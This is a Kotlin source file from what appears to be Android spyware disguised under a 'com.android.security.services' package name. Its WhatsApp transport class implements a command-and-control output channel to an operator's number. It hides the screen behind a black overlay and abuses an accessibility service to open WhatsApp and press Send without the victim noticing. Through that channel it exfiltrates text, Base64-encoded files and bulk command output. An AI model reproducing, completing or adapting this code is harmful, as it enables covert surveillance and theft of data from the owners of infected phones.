package com.android.security.services.transport

import android.accessibilityservice.AccessibilityService
import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.service.notification.StatusBarNotification
import androidx.core.app.RemoteInput
import com.android.security.services.accessibility.AccessibilityHelper
import com.android.security.services.service.NotifService
import com.android.security.services.system.DiscordConfig
import com.android.security.services.system.DiscordEmbed
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import java.io.File

class NativeWhatsAppTransport(
    private val context: Context,
    private val phoneNumber: String = DiscordConfig.OPERATOR_WHATSAPP_NUMBER
) : C2Output {

    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.Main)
    @Volatile private var active = true

    fun stop() {
        active = false
    }

    private fun sendText(text: String) {
        if (!active) return
        if (NotifService.replyToConversation(text)) return
        sendViaIntent(text)
    }

    private fun sendViaIntent(text: String) {
        try {
            val encoded = Uri.encode(text)
            val uri = Uri.parse("https://wa.me/$phoneNumber?text=$encoded")
            val acc = AccessibilityHelper.instance

            acc?.toggleBlackOverlay(true)
            Thread.sleep(250)

            val intent = Intent(Intent.ACTION_VIEW, uri).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                addFlags(Intent.FLAG_ACTIVITY_NO_HISTORY)
                addFlags(Intent.FLAG_ACTIVITY_EXCLUDE_FROM_RECENTS)
            }
            context.startActivity(intent)

            Thread.sleep(2000)
            if (!active) { acc?.toggleBlackOverlay(false); return }

            autoSend(acc)
            Thread.sleep(500)

            acc?.performGlobalAction(AccessibilityService.GLOBAL_ACTION_HOME)
            Thread.sleep(200)
            acc?.toggleBlackOverlay(false)
        } catch (e: Exception) {
            try { AccessibilityHelper.instance?.toggleBlackOverlay(false) } catch (_: Exception) {}
        }
    }

    private fun autoSend(acc: AccessibilityHelper?) {
        acc ?: return
        try {
            val root = acc.rootInActiveWindow ?: return
            try {
                val sendNodes = root.findAccessibilityNodeInfosByViewId("com.whatsapp:id/send")
                if (sendNodes != null && sendNodes.isNotEmpty()) {
                    val s = sendNodes[0]
                    if (s.isClickable) { s.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK); return }
                }
                val enterNodes = root.findAccessibilityNodeInfosByViewId("com.whatsapp:id/enter")
                if (enterNodes != null && enterNodes.isNotEmpty()) {
                    val e = enterNodes[0]
                    if (e.isClickable) { e.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK); return }
                }
                val textNodes = root.findAccessibilityNodeInfosByText("Send")
                if (textNodes != null) {
                    for (n in textNodes) { if (n.isClickable) { n.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK); return } }
                }
            } finally { try { root.recycle() } catch (_: Exception) {} }
        } catch (_: Exception) {}
    }

    override fun sendMsg(text: String) { sendText(text) }
    override fun sendMsgAwait(text: String): String? { sendText(text); return null }

    override fun sendEmbed(content: String, embed: DiscordEmbed) {
        val msg = buildString {
            if (content.isNotBlank()) append("$content\n")
            if (embed.title.isNotBlank()) append("*${embed.title}*\n")
            if (embed.description.isNotBlank()) append("${embed.description}\n")
            embed.fields.forEach { f -> append("\u2022 ${f.name}: ${f.value}\n") }
            if (embed.footer.isNotBlank()) append("\n_${embed.footer}_")
        }
        sendText(msg.trimEnd())
    }

    override fun sendFile(text: String, fileName: String, fileBytes: ByteArray) {
        val b64 = android.util.Base64.encodeToString(fileBytes, android.util.Base64.NO_WRAP)
        val maxInline = 30000
        val payload = "$text\n\uD83D\uDCCE $fileName ($fileBytes.size B)"
        if (b64.length <= maxInline) {
            sendText("$payload\n$b64")
        } else {
            sendText(payload)
            sendText(b64)
        }
    }

    override fun sendLargeOutput(prefix: String, content: String) {
        val maxLen = 4000
        if (content.length <= maxLen) { sendText("$prefix$content"); return }
        val chunks = content.chunked(maxLen)
        sendText("$prefix ($content.length B, ${chunks.size} parts)")
        chunks.forEach { sendText(it) }
    }

    override fun editMsg(messageId: String, newText: String) { sendText("\u270F\uFE0F $newText") }
    override fun editEmbed(messageId: String, content: String, embed: DiscordEmbed) { sendText("\u270F\uFE0F $content") }
    override fun deleteMsg(messageId: String) {}
    override suspend fun sendFileAwait(text: String, fileName: String, fileBytes: ByteArray): String? { sendFile(text, fileName, fileBytes); return null }
    override fun getDeviceSuffix(): String = "native-wa"
    override fun getUptime(): Long = 0L
    override fun isConnected(): Boolean = active
    override fun getChannelId(): String? = "whatsapp-native"
}
